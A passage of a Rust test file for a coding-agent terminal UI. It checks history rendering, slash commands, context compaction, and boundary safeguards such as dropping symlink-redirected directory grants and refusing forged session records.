        turn_id: turn_id.clone(),
        tool_call_id: tool_call_id.clone(),
        tool_name: "write_file".to_string(),
        arguments: serde_json::json!({ "path": "src/main.rs" }),
    });
    app.apply_runtime_event(RuntimeEvent::DiagnosticsUpdated {
        summary: "1 warning".to_string(),
        rendered: "warning: unused variable".to_string(),
    });
    assert!(
        app.history
            .iter()
            .all(|cell| !matches!(cell, HistoryCell::Diagnostics { .. }))
    );

    let result = deep_code_agent::ToolResult::success(
        "call_1",
        "write_file",
        "{\"path\":\"src/main.rs\",\"bytes_written\":10}",
    );
    app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
        turn_id: Some(turn_id),
        tool_call_id,
        result,
    });

    let tool_call_index = app
        .history
        .iter()
        .position(|cell| matches!(cell, HistoryCell::ToolCall { .. }))
        .expect("tool call");
    let diagnostics_index = app
        .history
        .iter()
        .position(|cell| matches!(cell, HistoryCell::Diagnostics { .. }))
        .expect("diagnostics");
    let tool_result_index = app
        .history
        .iter()
        .position(|cell| matches!(cell, HistoryCell::ToolResult { .. }))
        .expect("tool result");

    assert!(tool_call_index < diagnostics_index);
    assert!(diagnostics_index < tool_result_index);
}

#[test]
fn status_line_is_minimal_model_and_context() {
    let mut app = App::new();
    // Session id, checkpoint, and cost all exist but must NOT appear on the
    // always-on bar — it's CC-minimal (model + context). They live in `/status`.
    app.session_id = Some("session_1".to_string());
    app.last_checkpoint = Some("checkpoint_1".to_string());
    app.last_telemetry = Some(TurnTelemetry {
        effective_model: "deepseek-flash".to_string(),
        reasoning_effort: "high".to_string(),
        prompt_tokens: 100,
        completion_tokens: 20,
        cache_hit_tokens: Some(80),
        cache_miss_tokens: Some(20),
        session_cache_hit_tokens: 80,
        session_cache_miss_tokens: 20,
        session_cache_savings: deep_code_agent::CostEstimate::default(),
        prefix_status: deep_code_agent::PrefixStatus::Stable,
        context_window: 1_000_000,
        estimated_context_tokens: 120,
        context_usage_percent: 1,
        near_compaction_threshold: false,
        stream_retries: 0,
        turn_cost: deep_code_agent::CostEstimate {
            cny: 0.001,
            usd: 0.0001,
        },
        session_cost: deep_code_agent::CostEstimate {
            cny: 0.002,
            usd: 0.0002,
        },
    });

    let status = app.status_line();
    // The effective model in use, plus context headroom — nothing else.
    assert!(status.contains("deepseek-flash"), "{status}");
    assert!(status.contains("deepseek-flash high"), "{status}");
    assert!(!status.contains("thinking="), "{status}");
    assert!(status.contains("ctx 1%"), "{status}");
    // Cost, session id, and checkpoint belong in /status.
    assert!(!status.contains("session"), "{status}");
    assert!(!status.contains("checkpoint"), "{status}");
    assert!(!status.contains('¥'), "{status}");
}

#[test]
fn assistant_delta_renders_exactly_once() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "hi".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::AssistantDelta {
        turn_id: turn_id.clone(),
        text: "hel".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::AssistantDelta {
        turn_id: turn_id.clone(),
        text: "lo".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::TurnFinished {
        turn_id,
        usage: None,
        telemetry: None,
    });
    let assistant_cells = app
        .history
        .iter()
        .filter(|cell| matches!(cell, HistoryCell::Assistant { .. }))
        .count();
    assert_eq!(assistant_cells, 1, "one delta stream → one assistant cell");
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::Assistant { text }) if text == "hello"
    ));
}

#[test]
fn add_dir_command_refuses_bad_input_without_relaunching() {
    let mut app = App::new();
    let original_session = app.session_id.clone();

    // Empty argument → usage note.
    assert!(app.handle_slash_command("/add-dir"));
    assert!(app.status.contains("用法"), "status: {}", app.status);

    // Unresolvable path → resolve error, nothing granted.
    assert!(app.handle_slash_command("/add-dir does-not-exist-anywhere"));
    assert!(app.status.contains("无法解析"), "status: {}", app.status);

    // The workspace itself grants nothing → friendly no-op.
    let ws = app.workspace.clone();
    assert!(app.handle_slash_command(&format!("/add-dir {}", ws.display())));
    assert!(app.status.contains("工作区本身"), "status: {}", app.status);

    assert!(app.extra_roots.is_empty());
    assert_eq!(
        app.session_id, original_session,
        "refused input must not relaunch the runtime"
    );
}

#[test]
fn add_dir_blocked_while_streaming() {
    let mut app = App::new();
    app.is_streaming = true;
    let dir = tempfile::tempdir().unwrap();
    assert!(app.handle_slash_command(&format!("/add-dir {}", dir.path().display())));
    assert!(app.extra_roots.is_empty());
    assert!(app.status.contains("流式"), "status: {}", app.status);
}

#[test]
fn add_dir_grants_relaunches_and_persists_immediately() {
    let mut app = App::new();
    let session_before = app.session_id.clone().expect("test sessions persist");
    let extra = tempfile::tempdir().unwrap();
    let canonical = extra.path().canonicalize().unwrap();

    assert!(app.handle_slash_command(&format!("/add-dir {}", extra.path().display())));

    assert_eq!(app.extra_roots, vec![canonical.clone()]);
    assert!(app.status.contains("已授权"), "status: {}", app.status);
    // The transcript names the new boundary right where the action happened.
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if text.contains(&canonical.display().to_string())
    ));
    // Same session resumed, and the grant is already on disk — not parked
    // until a turn's persist().
    assert_eq!(app.session_id.as_deref(), Some(session_before.as_str()));
    let store = JsonSessionStore::for_workspace(app.workspace.clone()).unwrap();
    let record = store
        .load(&deep_code_agent::SessionId::parse(&session_before).unwrap())
        .unwrap();
    assert_eq!(record.extra_roots, vec![canonical.clone()]);

    // Granting the same directory again is a no-op with a note.
    assert!(app.handle_slash_command(&format!("/add-dir {}", extra.path().display())));
    assert!(
        app.status.contains("已在授权列表"),
        "status: {}",
        app.status
    );
    assert_eq!(app.extra_roots.len(), 1);
}

#[test]
fn clear_carries_grants_into_the_new_session() {
    let mut app = App::new();
    let extra = tempfile::tempdir().unwrap();
    let canonical = extra.path().canonicalize().unwrap();
    assert!(app.handle_slash_command(&format!("/add-dir {}", extra.path().display())));
    let granted_session = app.session_id.clone();

    assert!(app.handle_slash_command("/clear"));

    assert_ne!(
        app.session_id, granted_session,
        "clear starts a new session"
    );
    // Grants are process-scoped: the human granted them for this run, so the
    // fresh session inherits them (and is born with them persisted).
    assert_eq!(app.extra_roots, vec![canonical.clone()]);
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if text.contains(&canonical.display().to_string())
    ));
    let store = JsonSessionStore::for_workspace(app.workspace.clone()).unwrap();
    let id = app.session_id.clone().expect("new session persists");
    let record = store
        .load(&deep_code_agent::SessionId::parse(&id).unwrap())
        .unwrap();
    assert_eq!(record.extra_roots, vec![canonical]);
}

#[test]
fn runtime_rebuilds_drop_redirected_inherited_grants() {
    for clear in [false, true] {
        let workspace = tempfile::tempdir().unwrap();
        let mut app = App::launch(LaunchConfig {
            workspace: Some(workspace.path().to_path_buf()),
            ..LaunchConfig::default()
        })
        .unwrap();
        let old = app.workspace.join("approved");
        std::fs::create_dir(&old).unwrap();
        app.add_dir_command(old.to_str().unwrap());
        assert_eq!(
            app.extra_roots,
            vec![deep_code_agent::canonicalize(&old).unwrap()]
        );
        std::fs::rename(&old, app.workspace.join("old-approved")).unwrap();
        let outside = tempfile::tempdir().unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(outside.path(), &old).unwrap();
        #[cfg(windows)]
        if let Err(error) = std::os::windows::fs::symlink_dir(outside.path(), &old) {
            if error.raw_os_error() == Some(1314) {
                return;
            }
            panic!("cannot create grant redirect: {error}");
        }
        if clear {
            app.handle_slash_command("/clear");
        } else {
            app.relaunch_runtime().unwrap();
        }
        assert!(app.extra_roots.is_empty());
        assert!(app.history.iter().any(|cell| matches!(cell,
            HistoryCell::System { text } if text.contains("dropping inherited write grant")
        )));
    }
}

#[cfg(unix)]
#[test]
fn redirected_primary_refuses_rebuild_clear_and_diff_without_touching_the_target() {
    let root = tempfile::tempdir().unwrap();
    let workspace = root.path().join("workspace");
    let outside = tempfile::tempdir().unwrap();
    std::fs::create_dir(&workspace).unwrap();
    let mut app = App::launch(LaunchConfig {
        workspace: Some(workspace.clone()),
        ..LaunchConfig::default()
    })
    .unwrap();
    let runtime = Arc::clone(&app.runtime);
    let session = app.session_id.clone();
    std::fs::rename(&workspace, root.path().join("previous")).unwrap();
    std::os::unix::fs::symlink(outside.path(), &workspace).unwrap();
    assert!(app.relaunch_runtime().is_err());
    app.start_new_conversation();
    assert!(Arc::ptr_eq(&runtime, &app.runtime));
    assert_eq!(app.session_id, session);
    app.handle_slash_command("/diff");
    assert!(!outside.path().join(".deep-code").exists());
}

#[test]
fn switch_session_adopts_and_banners_the_records_grants() {
    let mut app = App::new();
    let extra = tempfile::tempdir().unwrap();
    let canonical = extra.path().canonicalize().unwrap();
    // A session in this workspace carrying its own grant, created out of band
    // (as if by an earlier `--add-dir` run).
    let store = JsonSessionStore::for_workspace(app.workspace.clone()).unwrap();
    let mut record = SessionRecord::new(app.workspace.clone(), "system")
        .with_extra_roots(vec![canonical.clone()]);
    store.save(&mut record).unwrap();

    app.switch_session(record).unwrap();
    super::session::tests::finish_scan(&mut app);

    // The display state must describe the adopted runtime's boundary, not the
    // (grantless) one this App launched with — and say so in the transcript.
    assert_eq!(app.extra_roots, vec![canonical.clone()]);
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if text.contains(&canonical.display().to_string())
    ));
}

#[test]
fn launch_refuses_to_hydrate_an_unverified_resume_record() {
    let workspace = tempfile::tempdir().unwrap();
    let ws = workspace.path().canonicalize().unwrap();
    let mut record = SessionRecord::new(ws.clone(), "system");
    record
        .entries
        .push(std::sync::Arc::new(deep_code_agent::SessionEntry::user(
            "forged transcript",
        )));

    let rejected_id = record.id.as_str().to_string();
    let app = App::launch(LaunchConfig {
        workspace: Some(ws),
        resume: Some(record),
        ..LaunchConfig::default()
    })
    .unwrap();

    assert_ne!(app.session_id.as_deref(), Some(rejected_id.as_str()));
    assert!(
        !app.history.iter().any(|cell| matches!(
            cell,
            HistoryCell::User { text } if text == "forged transcript"
        )),
        "unverified history must not reach the UI"
    );
    assert!(
        app.history.iter().any(|cell| matches!(
            cell,
            HistoryCell::System { text } if text.contains("cannot resume session")
        )),
        "the resume refusal must remain visible"
    );
}

/// Launch degradations must reach the transcript. `LaunchedRuntime::warnings`
/// documents "the consumer must surface these" — the library cannot write to
/// stderr because raw mode owns the screen — yet only `adopt_runtime` (the
/// runtime-SWAP path) was ever wired. So at STARTUP, the one moment a dead
/// `auto_allow` entry, a disabled tool group, an unavailable session store or a
/// failed checkpoint init is actually decided, every warning went on the floor.
///
/// The workspace here is a path UNDER A FILE: `create_dir_all` and
/// `canonicalize` both fail on it on every platform, so the degradation is
/// deterministic rather than dependent on directory permissions.
#[test]
fn launch_surfaces_runtime_warnings_in_the_transcript() {
    let blocker = tempfile::NamedTempFile::new().unwrap();
    let app = App::launch(LaunchConfig {
        workspace: Some(blocker.path().join("workspace")),
        ..LaunchConfig::default()
    })
    .unwrap();
    let warnings: Vec<&str> = app
        .history
        .iter()
        .filter_map(|cell| match cell {
            crate::history::HistoryCell::System { text } => Some(text.as_str()),
            _ => None,
        })
        .collect();
    assert!(
        warnings
            .iter()
            .any(|text| text.contains("workspace tools disabled")),
        "a launch that lost the write boundary must say so: {warnings:?}"
    );
    assert!(
        warnings
            .iter()
            .any(|text| text.contains("session persistence unavailable")),
        "a launch that cannot persist must say so: {warnings:?}"
    );
}

/// ...and must SURVIVE the rebuild that follows a swap.
///
/// `adopt_runtime` used to push the warnings straight into `history`, while
/// both callers that rebuild the transcript — `/clear` and `/resume` — call
/// `history.clear()` immediately afterwards. So the one path that produces the
/// security-relevant warnings ("dropping N write grant(s): they carry no valid
/// authorship tag", "dropping recorded grant X: it now resolves to Y") wrote
/// them and erased them in the same breath, leaving the user a restated
/// boundary with nothing explaining why it had narrowed.
///
/// The exhaustive destructuring in `adopt_runtime` guards against a field
/// never READ; this is the failure one step past that — read, then discarded.
#[test]
fn a_swap_that_degrades_keeps_its_warnings_after_the_transcript_is_rebuilt() {
    let directory = tempfile::tempdir().unwrap();
    // Keep the approved primary valid, while making persistence unavailable.
    std::fs::write(directory.path().join(".deep-code"), "blocked").unwrap();
    let mut app = App::launch(LaunchConfig {
        workspace: Some(directory.path().to_path_buf()),
        ..LaunchConfig::default()
    })
    .unwrap();

    // `/clear` relaunches with the same unavailable state directory.
    assert!(app.handle_slash_command("/clear"));

    let warnings: Vec<&str> = app
        .history
        .iter()
        .filter_map(|cell| match cell {
            crate::history::HistoryCell::System { text } => Some(text.as_str()),
            _ => None,
        })
        .collect();
    assert!(
        warnings
            .iter()
            .any(|text| text.contains("session persistence unavailable")),
        "the rebuilt transcript dropped the swap's warnings: {warnings:?}"
    );
}

/// The other three delivery points, which the test above only claimed.
///
/// Its doc named `/clear` **and** `/resume`, but the body drives `/clear`
/// alone — so deleting the flush in `switch_session` (the `/resume` path, and
/// the one that produces the grant-dropping warnings the doc cites) or either
/// flush in `relaunch_runtime` (`/model`, `/apikey`, `/logout`, `/add-dir`)
/// left all 200 tests green. Three of the four points were unguarded.
#[test]
fn every_swap_path_delivers_its_warnings() {
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    std::fs::write(workspace.join(".deep-code"), "blocked").unwrap();
    let degraded = |app: &App| -> bool {
        app.history.iter().any(|cell| match cell {
            crate::history::HistoryCell::System { text } => {
                text.contains("session persistence unavailable")
                    || text.contains("session store unavailable")
            }
            _ => false,
        })
    };

    // `/resume` rebuilds from an authenticated record and must retain the
    // warning explaining why a formerly granted directory was dropped.
    let resume_workspace = tempfile::tempdir().unwrap();
    let extra = tempfile::tempdir().unwrap();
    let mut app = App::launch(LaunchConfig {
        workspace: Some(resume_workspace.path().to_path_buf()),
        ..LaunchConfig::default()
    })
    .unwrap();
    let mut record = SessionRecord::new(app.workspace.clone(), "system")
        .with_extra_roots(vec![extra.path().canonicalize().unwrap()]);
    JsonSessionStore::for_pinned_workspace(&app.workspace)
        .unwrap()
        .save(&mut record)
        .unwrap();
    drop(extra);
    app.history.clear();
    app.switch_session(record).unwrap();
    super::session::tests::finish_scan(&mut app);
    assert!(
        app.history.iter().any(|cell| matches!(cell,
        HistoryCell::System { text } if text.contains("dropping recorded --add-dir grant"))),
        "/resume dropped the swap's warnings"
    );

    // `/model` & friends — relaunch_runtime does NOT clear the transcript.
    let mut app = App::launch(LaunchConfig {
        workspace: Some(workspace.clone()),
        ..LaunchConfig::default()
    })
    .unwrap();
    app.history.clear();
    app.relaunch_runtime().unwrap();
    assert!(degraded(&app), "relaunch_runtime dropped its warnings");

    // ...and says it once, not once per relaunch: the cause is still true
    // after each swap, so the identical block was re-appended every time.
    let before = app.history.len();
    app.relaunch_runtime().unwrap();
    app.relaunch_runtime().unwrap();
    assert_eq!(
        app.history.len(),
        before,
        "a still-true degradation was re-announced on every relaunch"
    );

    // A stale display id no longer triggers disk reload or resets live state.
    let mut app = App::launch(LaunchConfig {
        workspace: Some(workspace),
        ..LaunchConfig::default()
    })
    .unwrap();
    app.history.clear();
    app.session_id = Some("00000000-0000-0000-0000-000000000000".to_string());
    app.relaunch_runtime().unwrap();
    assert!(degraded(&app), "the runtime relaunch dropped its warnings");
}

#[test]
fn an_injected_mid_turn_prompt_retires_its_pending_entry() {
    let mut app = App::new();
    app.is_streaming = true;
    app.active_turn = Some(ActiveTurn::default());
    app.steering_queue.push(UserTurn::new("skip the tests"));

    app.apply_runtime_event(RuntimeEvent::UserMessageInjected {
        turn_id: deep_code_agent::TurnId("turn_1".to_string()),
        text: "skip the tests".to_string(),
    });

    // Retired, not merely hidden: the pending promise became an ordinary user
    // cell, which is also what stops the turn-end fallback re-sending it.
    assert!(
        app.steering_queue.is_empty(),
        "the injected prompt must leave the pending queue"
    );
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::User { text }) if text == "skip the tests"
    ));
    // Injection continues the same turn — it does not end it.
    assert!(app.is_streaming, "injecting a prompt must not end the turn");
}

#[tokio::test]
async fn unavailable_retries_leave_other_steering_in_the_queue() {
    let mut app = App::new();
    let stale = "stale".to_owned();
    let expired = UserTurn::new("expired retry").with_retry_drafts([stale.clone()]);
    let retired = UserTurn::new("retired retry").with_retry_drafts(["retired".into()]);
    let ordinary = UserTurn::new("ordinary follow-up");
    app.is_streaming = true;
    app.steering_queue = vec![expired, retired.clone(), ordinary.clone()];
    app.apply_runtime_event(RuntimeEvent::UserRetryUnavailable {
        turn_id: deep_code_agent::TurnId::new(),
        draft_ids: vec![stale],
    });
    assert_eq!(app.steering_queue, [retired, ordinary]);
    assert!(app.is_streaming);

    app.is_streaming = false;
    app.flush_steering_queue();
    assert!(app.steering_queue.is_empty());
    assert!(
        matches!(app.history.last(), Some(HistoryCell::User { text }) if text == "ordinary follow-up")
    );
    wait_for_retry_test_turn(&mut app).await;
}

#[test]
fn compact_is_refused_while_a_turn_streams() {
    let mut app = App::new();
    app.is_streaming = true;
    let before = app.history.len();

    assert!(app.handle_slash_command("/compact"));

    assert_eq!(app.status, tr(app.lang, TextId::BusyCompact).to_string());
    assert_eq!(
        app.history.len(),
        before,
        "a refused compaction must not touch the transcript"
    );
}

/// `/compact` on a session with nothing to fold reaches the runtime and reports
/// the no-op — the wiring, not the folding (that is the runtime's own test).
///
/// `multi_thread` because the command blocks on the runtime handle exactly as
/// `/restore` does, which a current-thread runtime cannot do.
#[tokio::test(flavor = "multi_thread")]
async fn compact_on_a_short_session_reports_nothing_to_do() {
    let mut app = App::new();
    let before = app.history.len();

    assert!(app.handle_slash_command("/compact"));
    assert!(app.compacting(), "the fold runs off the UI thread");
    assert_eq!(
        app.status,
        tr(app.lang, TextId::StatusCompacting).to_string()
    );
    settle_compaction(&mut app).await;

    assert_eq!(
        app.status,
        tr(app.lang, TextId::CompactedNothing).to_string()
    );
    assert_eq!(app.history.len(), before, "nothing folded, no cell");
}

/// Pump the UI channel until the in-flight compaction has reported back.
async fn settle_compaction(app: &mut App) {
    for _ in 0..500 {
        app.drain_stream_updates();
        if !app.compacting() {
            return;
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
    panic!("the compaction never reported back");
}

/// Pump the UI channel until the streaming turn has ended.
async fn settle_turn(app: &mut App) {
    for _ in 0..500 {
        app.drain_stream_updates();
        if !app.is_streaming {
            return;
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
    panic!("the turn never ended");
}

/// `/compact <focus>` hands the focus to the model's handover request, shows
/// the model's text as the compaction cell, and holds the composer while the
/// summary is being written.
#[tokio::test(flavor = "multi_thread")]
async fn compact_passes_the_focus_to_the_model_and_shows_its_summary() {
    let mut app = App::new();
    let captured = std::sync::Arc::new(std::sync::Mutex::new(None));
    app.runtime = Arc::new(deep_code_agent::AgentRuntime::new(
        BriefCapturingClient {
            last_user_message: Arc::clone(&captured),
        },
        deep_code_agent::ToolRegistry::new(),
    ));
    for index in 0..6 {
        app.insert_str_at_cursor(&format!("prompt {index}"));
        app.submit();
        settle_turn(&mut app).await;
    }

    assert!(app.handle_slash_command("/compact 只保留 prompt 0 的结论"));
    assert!(app.compacting());
    // Held, not queued or sent: the history is being rewritten underneath.
    let cells = app.history.len();
    app.insert_str_at_cursor("another prompt");
    app.submit();
    assert_eq!(app.input, "another prompt", "the draft is kept");
    assert_eq!(app.history.len(), cells);
    assert!(app.steering_queue.is_empty());
    app.clear_input();

    settle_compaction(&mut app).await;
    let brief = captured
        .lock()
        .unwrap()
        .clone()
        .expect("the summarizer was asked");
    assert!(brief.contains("只保留 prompt 0 的结论"), "{brief}");
    assert!(
        brief.contains("prompt 0") && !brief.contains("prompt 5"),
        "{brief}"
    );
    assert!(
        matches!(
            app.history.last(),
            Some(HistoryCell::Compaction { summary, archived_entries: 7, .. }) if summary == "ok"
        ),
        "{:?}",
        app.history.last()
    );
    assert!(!app.compacting());
}

/// Turns answer "ok"; the handover summarizer never answers at all.
struct StallingSummaryClient;

#[async_trait::async_trait]
impl deep_code_agent::LlmClient for StallingSummaryClient {
    fn provider_name(&self) -> &'static str {
        "stalling"
    }

    fn model(&self) -> &str {
        "stalling"
    }

    async fn stream_chat(
        &self,
        request: deep_code_agent::ChatRequest,
    ) -> deep_code_agent::AgentResult<deep_code_agent::AgentEventStream> {
        let summarizer = request
            .messages
            .first()
            .is_some_and(|message| message.content.text().contains("Session handover"));
        let stream = async_stream::try_stream! {
            if summarizer {
                std::future::pending::<()>().await;
            }
            yield deep_code_agent::AgentEvent::TextDelta { text: "ok".to_string() };
            yield deep_code_agent::AgentEvent::finish("stop");
        };
        Ok(Box::pin(stream))
    }
}

/// Esc and Ctrl+C stop a running `/compact`, and the history stays as it was.
/// Neither used to reach it: with no turn streaming, Esc on the empty composer
/// armed quit — the very advice the busy message gave — and the next Esc left
/// the app mid-compaction.
#[tokio::test(flavor = "multi_thread")]
async fn esc_and_ctrl_c_cancel_a_running_compact() {
    for key in ["Esc", "Ctrl+C"] {
        let mut app = App::new();
        app.runtime = Arc::new(deep_code_agent::AgentRuntime::new(
            StallingSummaryClient,
            deep_code_agent::ToolRegistry::new(),
        ));
        for index in 0..6 {
            app.insert_str_at_cursor(&format!("prompt {index}"));
            app.submit();
            settle_turn(&mut app).await;
        }
        let cells = app.history.len();
        assert!(app.handle_slash_command("/compact"));
        assert!(app.compacting());
        // Another state-changing command is refused with the compaction's own
        // message, which names the way out.
        assert!(app.handle_slash_command("/restore abc"));
        assert_eq!(app.status, tr(app.lang, TextId::BusyCompacting), "{key}");

        match key {
            "Esc" => app.handle_escape(),
            _ => app.handle_ctrl_c(),
        }
        assert!(
            app.quit_armed.is_none(),
            "{key} cancelled the compaction; it did not arm quit"
        );
        settle_compaction(&mut app).await;
        assert_eq!(app.status, tr(app.lang, TextId::CompactCancelled), "{key}");
        assert!(!app.should_quit);
        assert_eq!(app.history.len(), cells, "{key}: nothing folded");
        let wire = app.runtime.session_messages().await;
        assert!(
            wire.iter()
                .any(|message| message.content.text() == "prompt 0"),
            "{key}: {wire:?}"
        );
    }
}

/// A compaction task that ends without answering (a panic) releases the busy
/// state. Its channel was re-installed as if more were coming, and `compacting`
/// stayed set: every prompt and runtime swap refused until a restart.
#[test]
fn a_compaction_that_never_answers_releases_the_composer() {
    let mut app = App::new();
    let (tx, rx) = mpsc::unbounded_channel();
    app.ui_rx = Some(rx);
    app.compaction = Some(RunningCompaction::new());
    drop(tx);

    assert!(app.drain_stream_updates());
    assert!(!app.compacting());
    assert!(!app.runtime_busy());
    assert!(app.ui_rx.is_none());
    assert_eq!(
        app.status,
        tr_with(
            app.lang,
            TextId::CompactFailed,
            &[("reason", "the compaction task stopped without an answer")]
        )
    );
}

/// `/compact` that folded nothing says why, in the transcript, and that the
/// history is as it was.
#[test]
fn a_compact_that_could_not_fold_says_why() {
    let mut app = App::new();
    let before = app.history.len();
    app.finish_compaction(deep_code_agent::CompactNowOutcome::Offline);
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if *text == tr(app.lang, TextId::CompactOffline)
    ));
    app.finish_compaction(deep_code_agent::CompactNowOutcome::Failed(
        "no reply within 180s".to_string(),
    ));
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if text.contains("no reply within 180s")
    ));
    assert_eq!(app.history.len(), before + 2);
    app.finish_compaction(deep_code_agent::CompactNowOutcome::Cancelled);
    assert_eq!(app.status, tr(app.lang, TextId::CompactCancelled));
    assert_eq!(
        app.history.len(),
        before + 2,
        "a cancel is the user's own act"
    );
}

/// While a compaction inside the turn waits on the summarizer, the activity
/// label says so; the turn's next event ends it.
#[test]
fn a_compaction_inside_the_turn_names_the_wait() {
    let mut app = App::new();
    app.is_streaming = true;
    app.streaming_since = Some(std::time::Instant::now());
    app.apply_runtime_event(RuntimeEvent::CompactionStarted);
    let (label, clock) = app.streaming_activity().unwrap();
    assert!(label.ends_with("压缩上下文中"), "{label}");
    assert!(
        clock.starts_with(" · ") && clock.ends_with('s'),
        "{clock:?}"
    );
    app.apply_runtime_event(RuntimeEvent::Warning {
        message: "skipped".to_string(),
    });
    let (label, _) = app.streaming_activity().unwrap();
    assert!(label.contains("生成中"), "{label}");
}

/// A focus pasted after `/compact ` reaches the summarizer as text. The command
/// used to run on the composer's display text, so the model was asked to pay
/// attention to `[粘贴 #1 +3 行]` and the pasted list went with the composer.
#[tokio::test(flavor = "multi_thread")]
async fn a_pasted_compact_focus_reaches_the_summarizer() {
    let mut app = App::new();
    let captured = std::sync::Arc::new(std::sync::Mutex::new(None));
    app.runtime = Arc::new(deep_code_agent::AgentRuntime::new(
        BriefCapturingClient {
            last_user_message: Arc::clone(&captured),
        },
        deep_code_agent::ToolRegistry::new(),
    ));
    for index in 0..6 {
        app.insert_str_at_cursor(&format!("prompt {index}"));
        app.submit();
        settle_turn(&mut app).await;
    }

    app.insert_str_at_cursor("/compact ");
    app.paste_str("keep:\n- the parser decision\n- the failing test names\n".to_string());
    assert!(
        app.input.contains("[粘贴 #"),
        "folded into a chip: {}",
        app.input
    );
    app.submit();
    assert!(app.compacting());
    settle_compaction(&mut app).await;

    let brief = captured
        .lock()
        .unwrap()
        .clone()
        .expect("the summarizer was asked");
    assert!(brief.contains("- the failing test names"), "{brief}");
    assert!(!brief.contains("[粘贴"), "{brief}");
}

/// A query pasted after `/find ` is searched for as the text it is, not as its
/// chip's label.
#[test]
fn a_pasted_find_query_is_searched_as_text() {
    let mut app = App::new();
    let mut lines: Vec<String> = (0..20).map(|index| format!("line {index}")).collect();
    lines[7] = "error[E0308]: mismatched types".to_string();
    app.transcript = Some(TranscriptSnapshot {
        x: 0,
        y: 0,
        width: 80,
        height: 10,
        scroll_top: 0,
        lines,
        fold_headers: Vec::new(),
    });
    app.insert_str_at_cursor("/find ");
    app.paste_str("error[E0308]: mismatched types\n".to_string());
    assert!(
        app.input.contains("[粘贴 #"),
        "folded into a chip: {}",
        app.input
    );
    app.submit();
    assert_eq!(
        app.find_state.as_ref().map(|(_, line)| *line),
        Some(7),
        "{}",
        app.status
    );
}

/// A `/` followed by a pasted word is text, not a command the paste assembled:
/// the command word has to be typed.
#[test]
fn a_pasted_word_after_a_slash_is_not_a_command() {
    let mut app = App::new();
    app.is_streaming = true;
    let cells = app.history.len();
    app.insert_str_at_cursor("/");
    app.paste_str("help\n".to_string());
    assert!(
        app.input.contains("[粘贴 #"),
        "folded into a chip: {}",
        app.input
    );
    app.submit();
    assert_eq!(app.history.len(), cells, "no /help output");
    assert_eq!(
        app.steering_queue
            .iter()
            .map(|prompt| prompt.text.trim())
            .collect::<Vec<_>>(),
        vec!["/help"],
        "sent as text"
    );
}

/// `/model`, `/apikey` and `/logout` are refused before they write anything
/// while the runtime is busy. They used to save the global config first and
/// only then find the relaunch refused: the change reached the next session and
/// not this one.
#[test]
fn config_commands_write_nothing_while_the_runtime_is_busy() {
    for command in ["/model flash", "/apikey sk-0123456789abcdef", "/logout"] {
        for busy in ["streaming", "compacting"] {
            let dir = tempfile::tempdir().unwrap();
            let mut app = App::new();
            app.global_config_path = Some(dir.path().join("config.toml"));
            match busy {
                "streaming" => app.is_streaming = true,
                _ => app.compaction = Some(RunningCompaction::new()),
            }
            assert!(app.handle_slash_command(command), "{command}");
            assert!(
                !app.global_config().exists(),
                "{command} while {busy} wrote the config"
            );
            let expected = if busy == "compacting" {
                TextId::BusyCompacting
            } else {
                TextId::BusyRelaunchConfig
            };
            assert_eq!(app.status, tr(app.lang, expected), "{command} while {busy}");
        }
    }
}

/// A long turn that ends in an error rings like one that finished, and so does
/// a long `/compact` — unless the user cancelled it, being the one person
/// already looking.
#[test]
fn long_failed_turns_and_long_compactions_notify() {
    let mut app = App::new();
    app.is_streaming = true;
    app.streaming_since =
        std::time::Instant::now().checked_sub(NOTIFY_MIN_TURN + std::time::Duration::from_secs(1));
    app.apply_runtime_event(RuntimeEvent::Error {
        kind: deep_code_agent::RuntimeFailureKind::Execution,
        usage: None,
        turn_id: None,
        message: "boom".to_string(),
    });
    assert_eq!(app.take_notification(), Some(Notification::TurnFailed));

    let long_ago =
        std::time::Instant::now().checked_sub(NOTIFY_MIN_TURN + std::time::Duration::from_secs(1));
    for (outcome, rings) in [
        (deep_code_agent::CompactNowOutcome::NothingToFold, true),
        (
            deep_code_agent::CompactNowOutcome::Failed("boom".to_string()),
            true,
        ),
        (deep_code_agent::CompactNowOutcome::Cancelled, false),
    ] {
        let mut app = App::new();
        app.compaction = Some(RunningCompaction {
            cancel: deep_code_agent::CancellationToken::new(),
            since: long_ago.unwrap(),
        });
        app.apply_ui_update(UiUpdate::Compacted(Box::new(outcome.clone())));
        assert_eq!(
            app.take_notification(),
            rings.then_some(Notification::CompactionFinished),
            "{outcome:?}"
        );
        assert!(!app.compacting());
    }

    let mut quick = App::new();
    quick.compaction = Some(RunningCompaction::new());
    quick.apply_ui_update(UiUpdate::Compacted(Box::new(
        deep_code_agent::CompactNowOutcome::NothingToFold,
    )));
    assert_eq!(quick.take_notification(), None, "a quick one stays silent");
}

/// `/context` exists because the transcript and the model's context diverge: it
/// lists the wire messages, not the cells above them.
#[tokio::test(flavor = "multi_thread")]
async fn context_lists_the_wire_messages_not_the_transcript() {
    let mut app = App::new();
    let before = app.history.len();

    assert!(app.handle_slash_command("/context"));

    assert_eq!(app.history.len(), before + 1);
    let Some(HistoryCell::System { text }) = app.history.last() else {
        panic!("expected a system cell, got {:?}", app.history.last());
    };
    assert!(text.contains("模型当前上下文"), "{text}");
    // The system prompt is on the wire from the start, so it is message 1 — and
    // `1. system` is also the assertion that the lines carry wire roles.
    assert!(text.contains("1. system"), "{text}");
}

/// A context longer than the listing window keeps BOTH ends: the folded summary
/// lives at the front of a compacted context and the retained tail at the back,
/// so eliding only the middle is the shape that shows the reader what changed.
#[test]
